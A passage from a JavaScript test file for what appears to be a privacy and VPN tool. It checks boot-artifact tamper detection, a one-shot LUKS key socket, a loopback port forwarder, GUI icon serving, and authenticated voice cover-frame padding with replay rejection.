      { path: kFile, expectedSha512: createHash("sha512").update("kernel-bytes-v1").digest("hex") },
      { path: iFile, expectedSha512: createHash("sha512").update("initrd-bytes-v1").digest("hex") },
    ];
    const okBoot = verifyBootArtifacts(artifacts);
    assert.equal(okBoot.length, 2);
    assert.equal(okBoot[0].verified, true);
    fs.writeFileSync(kFile, "EVIL-MAID-TAMPERED");
    assert.throws(() => verifyBootArtifacts(artifacts), /evil-maid|mismatch/i);

    // Guest port-agent parser
    assert.deepEqual(
      parseGuestPortAgentLine("FT_PORTS:22,80,443,8080").map((p) => p.guestPort),
      [22, 80, 443, 8080],
    );
    assert.equal(parseGuestPortAgentLine("not-valid"), null);

    // One-shot RAM-only LUKS2 key socket (delivers exact 64B once, zeroizes, refuses 2nd read)
    const rawKey = new Uint8Array(randomBytes(64));
    const expectedHex = Buffer.from(rawKey).toString("hex");
    const sockPath = path.join(tmpDir, "luks.sock");
    const oneShot = createOneShotLuksKeySocket({ socketPath: sockPath, keyBytes: rawKey, timeoutMs: 5000 });
    await oneShot.start();
    try {
      const received = await new Promise((resolve, reject) => {
        const chunks = [];
        const c = net.createConnection(sockPath);
        c.on("data", (d) => chunks.push(d));
        c.on("end", () => resolve(Buffer.concat(chunks)));
        c.on("error", reject);
      });
      assert.equal(received.toString("hex"), expectedHex);
      assert.equal(oneShot.wasDelivered(), true);
      assert.equal(oneShot.isZeroized(), true);
      // 2nd connection must fail (socket closed & unlinked after single delivery)
      await assert.rejects(
        () => new Promise((resolve, reject) => {
          const c = net.createConnection(sockPath);
          c.on("connect", () => { c.destroy(); resolve(); });
          c.on("error", reject);
        }),
      );
    } finally {
      oneShot.cleanup();
    }

    // Live loopback TCP port forwarder
    const echo = net.createServer((s) => s.pipe(s));
    await new Promise((r) => echo.listen(0, "127.0.0.1", r));
    const echoPort = echo.address().port;
    const fwd = createDinsPortForwarder({
      targetHost: "127.0.0.1",
      targetPort: echoPort,
      listenPort: 0,
    });
    try {
      const fInfo = await fwd.start();
      const reply = await new Promise((resolve, reject) => {
        const c = net.createConnection(fInfo.port, "127.0.0.1", () => c.write("hello-dins"));
        c.once("data", (d) => { c.destroy(); resolve(d.toString("utf8")); });
        c.on("error", reject);
      });
      assert.equal(reply, "hello-dins");
    } finally {
      await fwd.stop();
      await new Promise((r) => echo.close(r));
    }

    // GUI server serves all local SVG icons with HTTP 200 and image/svg+xml
    const gui = createGuiServer({ port: 0, nodeUrl: "http://127.0.0.1:1", dataDir: tmpDir });
    const started = await gui.start();
    try {
      const iconRes = await fetch(`http://127.0.0.1:${started.port}/icons/vpn/mullvad.svg`);
      assert.equal(iconRes.status, 200);
      assert.match(iconRes.headers.get("content-type") || "", /image\/svg\+xml/);
      const svgBody = await iconRes.text();
      assert.ok(svgBody.includes("<svg"));
    } finally {
      await gui.stop();
    }
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test("Sprint D: VoDINS constant-rate silence cover padding (CHANNEL_CLASSES.COVER) with authenticated cover-bit AAD", () => {
  const alice = makeActor("555-022-0001");
  const bob = makeActor("555-022-0002");
  const { offer, session: caller } = createCallOffer({ caller: alice, callee: bob });
  const { answer, session: callee } = acceptCallOffer(offer, bob);
  completeCallHandshake(caller, answer);

  const coverFrame = createCoverVoiceFrame(caller);
  assert.equal(coverFrame.cover, true);
  assert.equal(coverFrame.wfqClass, VODINS_WFQ_COVER_CLASS);
  // 160 bytes payload + 16 bytes GCM auth tag = 176 bytes = 352 hex chars
  assert.equal(coverFrame.ct.length, (VODINS_COVER_FRAME_BYTES + 16) * 2);

  // Flipping cover=false must fail AEAD authentication
  assert.throws(() => openVoiceFrame(callee, { ...coverFrame, cover: false }));

  // Authentic cover frame decrypts cleanly, returns empty audio (no speaker playout), and counts rxCoverFrames
  const dec = openVoiceFrame(callee, coverFrame);
  assert.equal(dec.cover, true);
  assert.equal(dec.audio.byteLength, 0);
  assert.equal(callee.stats.rxCoverFrames, 1);

  // Replay of cover frame must still be rejected by the 64-frame sliding window
  assert.throws(() => openVoiceFrame(callee, coverFrame), /Replayed/i);
});

